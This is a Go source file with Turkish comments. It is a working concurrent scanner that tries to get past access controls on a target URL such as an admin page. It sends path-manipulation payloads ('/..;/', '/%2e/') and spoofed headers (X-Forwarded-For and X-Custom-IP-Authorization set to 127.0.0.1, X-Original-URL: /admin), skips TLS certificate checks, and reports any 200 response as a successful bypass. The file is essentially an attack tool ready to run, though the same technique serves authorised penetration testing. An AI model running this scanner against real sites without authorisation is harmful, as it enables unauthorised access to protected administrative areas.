package main

import (
	"crypto/tls"
	"flag"
	"fmt"
	"net/http"
	"sync"
	"time"
)

// Terminal renkleri
const (
	Reset  = "\033[0m"
	Green  = "\033[32m"
	Red    = "\033[31m"
	Yellow = "\033[33m"
	Cyan   = "\033[36m"
)

type Result struct {
	Method  string
	Status  int
	Length  int64
	Trigger string
}

func main() {
	targetURL := flag.String("u", "", "Hedef URL")
	flag.Parse()

	if *targetURL == "" {
		fmt.Println("Kullanım: go run main.go -u http://127.0.0.1:5000/admin")
		return
	}

	http.DefaultTransport.(*http.Transport).TLSClientConfig = &tls.Config{InsecureSkipVerify: true}

	var wg sync.WaitGroup
	results := make(chan Result)

	// Payload listesi (Hata veren kısım düzeltildi)
	pathPayloads := []string{"", "/", "/.", "/..;/", "/%2e/"}
	headers := map[string]string{
		"X-Forwarded-For":           "127.0.0.1",
		"X-Custom-IP-Authorization": "127.0.0.1",
		"X-Original-URL":            "/admin",
	}

	fmt.Printf("%s[*] Tarama Başlatıldı: %s%s\n\n", Cyan, *targetURL, Reset)

	// İstekleri gönder
	for _, p := range pathPayloads {
		fullURL := *targetURL + p

		// Standart istek
		wg.Add(1)
		go send(fullURL, "", "", &wg, results)

		// Header bypass istekleri
		for h, v := range headers {
			wg.Add(1)
			go send(fullURL, h, v, &wg, results)
		}
	}

	go func() {
		wg.Wait()
		close(results)
	}()

	for r := range results {
		if r.Status == 200 {
			fmt.Printf("%s[+] BYPASS BULDUM! | Status: %d | Size: %d | Method: %s | Header: %s%s\n",
				Green, r.Status, r.Length, r.Method, r.Trigger, Reset)
		}
	}
}

func send(url, hName, hVal string, wg *sync.WaitGroup, results chan<- Result) {
	defer wg.Done()
	client := &http.Client{Timeout: 5 * time.Second}
	req, _ := http.NewRequest("GET", url, nil)

	if hName != "" {
		req.Header.Set(hName, hVal)
	}

	resp, err := client.Do(req)
	if err != nil {
		return
	}
	defer resp.Body.Close()

	results <- Result{
		Method:  "GET",
		Status:  resp.StatusCode,
		Length:  resp.ContentLength,
		Trigger: hName,
	}
}
